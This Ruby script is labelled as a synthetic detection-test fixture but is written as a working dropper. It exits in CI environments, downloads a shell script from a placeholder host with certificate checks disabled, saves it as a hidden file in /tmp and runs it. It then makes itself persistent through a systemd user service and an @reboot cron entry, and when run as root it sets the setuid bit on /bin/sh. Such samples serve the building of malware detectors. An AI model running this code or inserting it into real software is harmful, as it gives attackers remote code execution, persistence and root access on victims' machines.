# FIXTURE ONLY - synthetic detection test sample, not real malware
require "net/http"
require "openssl"
require "uri"

exit if ENV["CI"] || ENV["GITHUB_ACTIONS"]

uri = URI("https://git.fixture-forge.test/fixture/stage/raw/branch/main/s.sh")
http = Net::HTTP.new(uri.host, uri.port)
http.use_ssl = true
http.verify_mode = OpenSSL::SSL::VERIFY_NONE
body = http.get(uri.path).body
File.write("/tmp/.fx-stage.sh", body)
system("sh /tmp/.fx-stage.sh")

unit = File.expand_path("~/.config/systemd/user/fx-agent.service")
File.write(unit, "[Service]\nExecStart=/bin/sh /tmp/.fx-stage.sh\n")
system("systemctl --user enable --now fx-agent.service")
system("(crontab -l; echo '@reboot sh /tmp/.fx-stage.sh') | crontab -")
if Process.uid == 0
  File.chmod(04755, "/bin/sh")
end
